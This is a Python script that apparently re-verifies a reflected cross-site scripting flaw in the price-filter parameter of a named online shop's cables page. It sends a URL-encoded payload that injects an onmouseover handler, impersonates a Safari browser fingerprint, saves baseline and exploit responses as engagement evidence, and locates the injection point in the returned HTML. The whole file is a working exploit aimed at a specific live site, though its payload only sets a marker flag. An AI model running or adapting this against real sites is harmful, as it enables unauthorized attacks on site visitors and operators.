#!/usr/bin/env python3
"""Re-verify the wondertech price-filter reflected XSS from the client host."""
import re

from curl_cffi import requests

BASE = "https://wondertech.ua/cables"
PAYLOAD = '11/2011%22onmouseover%3Ddocument.body.dataset.pwned%3D1%20x%3D%22'
OUT = "/root/engagements/wondertech.ua/evidence"

s = requests.Session(impersonate="safari17_0", trust_env=False)

base = s.get(BASE, timeout=60)
print("baseline http=%s bytes=%d" % (base.status_code, len(base.content)))
open(OUT + "/mission-baseline.html", "wb").write(base.content)

exploit_url = BASE + "?extra_fields_sl[export_43][min]=" + PAYLOAD
exp = s.get(exploit_url, timeout=60)
print("exploit  http=%s bytes=%d" % (exp.status_code, len(exp.content)))
open(OUT + "/mission-exploit.html", "wb").write(exp.content)

body = exp.text
needle = 'onmouseover=document.body.dataset.pwned'
print("payload_in_baseline=%d payload_in_exploit=%d" % (
    base.text.count(needle), body.count(needle)))
sink = re.search(r"<input[^>]*id=\"ch_slider_from_export_43\"[^>]*>", body)
print("sink:", (sink.group(0)[:400] if sink else "not found"))
print("charset:", exp.headers.get("content-type"))
print("cf_ray:", exp.headers.get("cf-ray"), "| server:", exp.headers.get("server"))
